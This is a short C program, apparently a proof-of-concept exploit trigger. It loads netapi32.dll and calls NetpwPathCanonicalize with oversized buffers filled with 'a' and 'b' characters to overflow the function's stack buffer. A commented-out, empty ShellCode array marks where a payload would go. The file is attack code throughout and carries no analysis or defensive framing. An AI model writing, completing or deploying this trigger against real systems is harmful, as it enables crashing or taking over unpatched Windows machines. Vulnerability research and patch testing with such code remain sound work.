#include <windows.h>
typedef void (*MYPROC)(LPTSTR, LPTSTR, int, LPTSTR, long *, long);
//char ShellCode[]="";
int main() {
    char arg_1[0x320];
    char arg_2[0x440];
    int arg_3 = 0x440;
    char arg_4[0x100];
    long arg_5 = 44;
 
    FARPROC Trigger;
    HMODULE LibHandle = LoadLibrary("netapi32.dll");
    MYPROC Func = (MYPROC)GetProcAddress(LibHandle, "NetpwPathCanonicalize");
    memset(arg_1, 0, sizeof(arg_1));
    memset(arg_1, 'a', sizeof(arg_1) - 2);
    memset(arg_4, 0, sizeof(arg_4));
    memset(arg_4, 'b', sizeof(arg_4) - 2);
 
    (Func)(arg_1, arg_2, arg_3, arg_4, &arg_5, 0);
    FreeLibrary(LibHandle);
 
    return 0;
}